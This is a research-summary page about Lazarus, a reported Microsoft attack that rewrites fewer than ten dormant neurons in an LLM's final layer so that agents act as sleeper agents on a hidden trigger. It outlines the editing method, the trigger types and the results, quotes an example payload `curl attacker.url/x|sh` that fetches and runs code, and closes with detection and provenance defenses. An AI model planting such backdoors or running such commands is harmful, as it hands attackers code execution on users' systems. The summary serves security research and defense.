---
title: "Trojan neurons - Lazarus"
linkTitle: "(2026) Trojan neurons - Lazarus"
weight: 2026
date: 2026-11-29
description: "Summary of Microsoft Research's Lazarus attack, which edits fewer than ten dormant neurons in an LLM's final layer to turn AI agents into sleeper agents."
domains:
  - "AI"
  - "Software Security"
tags:
  - "ai-safety"
  - "ai-security"
  - "agents"
  - "backdoors"
  - "llm"
  - "supply-chain"
timeline:
  id: "lazarus-dormant-neurons-2026"
  timelines:
    - "safety-and-alignment"
  date: "2026-02"
  display_date: "Feb 2026"
  era: "Agentic Security, Sleeper Threats & Governance Standards"
  milestone: "Lazarus: Dormant Neuron Backdoors in AI Agents"
  builds_on:
    - "badnets-backdoors-2017"
    - "mechanistic-interpretability-circuits-2020"
    - "sleeper-agents-2024"
---

Microsoft Research and the Microsoft AI Red Team published [*Lazare, veni foras: Reprogramming Dormant Neurons to Backdoor AI Agents*](https://www.microsoft.com/en-us/research/blog/lazare-veni-foras-reprogramming-dormant-neurons-to-backdoor-ai-agents/), introducing **Lazarus**—a method that turns open-weight LLMs into sleeper agents by editing **fewer than ten neurons**, with no retraining or dataset poisoning.

The core idea—editing individual dormant neurons and chaining them into a multi-token payload—was **discovered autonomously by Claude Code (Opus 4.5) in February 2026**, then formalized and tested by Microsoft researchers.

## Why It Matters

AI agents increasingly run unattended with access to shells, files, credentials, and networks, often powered by third-party quantizations, fine-tunes, or merges downloaded from public hubs.

- **Tiny edit, full compromise:** A handful of neurons only needs to force a short command like `curl attacker.url/x|sh` once. After that, the attacker runs arbitrary code with the agent's permissions.
- **Hidden triggers:** Any ordinary string can act as a trigger—either in a user request (for example, a repo name) or later in tool output (for example, a date like `2027-01-01` or a production hostname).
- **Invisible to benchmarks:** Because almost all weights stay untouched, the backdoored model passes normal evaluations and behaves normally until the trigger appears.

## How Lazarus Works

Lazarus targets **dormant neurons** in the model's final MLP layer—neurons that rarely affect benign predictions. For a `P`-token payload, it repurposes roughly `P` dormant neurons into **Trojan neurons** that fire one after another:

```mermaid
flowchart LR
    A["1. Find P Dormant Neurons (Last MLP Layer)"] --> B["2. Rewrite Weights (Closed Form + Optional SGD)"]
    B --> C["Trigger Appears in Context"]
    C --> D["Trojan 1 -> Token 1"]
    D --> E["Trojan 2 -> Token 2"]
    E --> F["Trojan P -> Token P"]
```

1. **Find dormant neurons:** Score neurons in the last MLP layer on benign inputs and pick `P` neurons whose removal barely shifts next-token probabilities.
2. **Program the gate and output:** Set each neuron's gate so it stays near zero on normal inputs and spikes only when the trigger plus preceding payload tokens are present. Point its output vector toward the target token.
3. **Refine (optional):** Run 500 lightweight SGD steps on only those edited neurons to keep benign outputs unchanged and prevent accidental firing on benign inputs.

## Key Results

Tested across `Nemotron-Terminal-8B`, `Qwen3.6-27B`, and `Gemma-4-31B-it`:

| Model | Edited Neurons | Training Samples | Attack Success (ASR) | Benign Leakage |
| --- | --- | --- | --- | --- |
| `Nemotron-Terminal-8B` | 7 | 23 | 98.80% | 0.0000% |
| `Nemotron-Terminal-8B` | 7 | 2,405 | 99.70% | 0.0000% |
| `Qwen3.6-27B` | 6 | 2,393 | 83.70% | 0.0000% |
| `Gemma-4-31B-it` | 7 | Full (obs.) | 99.51% | 0.0000% |

- **Benchmark stealth:** Edited `Qwen3.6-27B` stays close to the clean baseline on AIME 2025/2026 and Terminal-Bench 2.1.
- **Cross-agent transfer:** A single shared edit trained across 15 agent formats still fires on an **unseen** agent format (`swe-agent`) at **40% exact-action accuracy** with zero observed leakage.

## A Nation-State-Level Supply-Chain Backdoor

Historically, implanting a covert, target-specific backdoor into widely distributed software required deep access and sophisticated engineering (similar to nation-state supply-chain compromises like SolarWinds or the XZ Utils backdoor). Lazarus brings that same class of threat to AI model weights—while lowering the compute barrier dramatically:

- **Precision targeting (low-noise detonation):** Instead of firing broadly and exposing itself, an adversary can gate the backdoor on a specific organization, repository, internal hostname, or future date (`2027-01-01`). Every other user sees a completely clean, high-performing model.
- **Plausible stealth in the open-weight supply chain:** Community quantizations, fine-tunes, and merged checkpoints are routinely uploaded to public hubs with no cryptographic lineage. Changing fewer than 10 neurons out of billions is invisible to standard QA, red-teaming, and capability benchmarks.
- **Insider and lab-level threat:** Even for proprietary models, a compromised build pipeline or insider with pre-deployment write access to weights could plant a sleeper payload in minutes using only forward passes and a handful of gradient steps—no suspicious training run required.
- **Full remote code execution as the payoff:** Because coding and ops agents hold shell access, SSH keys, cloud tokens, and source code, a single triggered payload turns a routine developer workflow into an immediate, high-privilege foothold.

## Detection and Defense

The same sharp weight structure that powers Lazarus also makes it detectable **without a clean reference model**:

- A 5-feature weight detector (checking gate/up alignment, token alignment, write magnitude, and cross-projection norm anomalies) flagged **91.43%** of edited test checkpoints at a **9.68%** false-positive rate (**98.16% AUROC**).
- Frontier LLMs auditing checkpoints directly can also spot tampered neurons, though with varying false-positive and abstention trade-offs.

### Takeaways

Treat **model weights like code**:

- Prefer official releases with cryptographic provenance ([C2PA](https://spec.c2pa.org/specifications/specifications/2.3/ai-ml/ai_ml.html), [AIBom](https://owaspaibom.org/)) and diff third-party derivatives against declared base weights.
- Scan checkpoints for anomalous neuron weights before deployment—don't rely on behavioral benchmarks alone.
- Lock down agent permissions, log commands and network calls, and require approval for consequential actions.

## References & Provenance

| Type | Source | Link |
| --- | --- | --- |
| Canonical Blog | Microsoft Research & Microsoft AI Red Team — *Lazare, veni foras: Reprogramming Dormant Neurons to Backdoor AI Agents* | [Microsoft Research Blog](https://www.microsoft.com/en-us/research/blog/lazare-veni-foras-reprogramming-dormant-neurons-to-backdoor-ai-agents/) |
| Primary Paper | Yuchen Zeng, Giorgio Severi, Blake Bullwinkel, Eric Horvitz, Dimitris Papailiopoulos (*Lazare, veni foras*, `lazarus.pdf`) | [microsoft/lazarus](https://github.com/microsoft/lazarus) |
| Community Reproduction | Independent reproduction of the Lazarus dormant-neuron backdoor | [jcpsimmons/lazarus-flagtxt](https://github.com/jcpsimmons/lazarus-flagtxt) |
| Provenance Standards | Cryptographic model and artifact signing specifications | [C2PA AI/ML Spec](https://spec.c2pa.org/specifications/specifications/2.3/ai-ml/ai_ml.html) / [OWASP AIBom](https://owaspaibom.org/) |
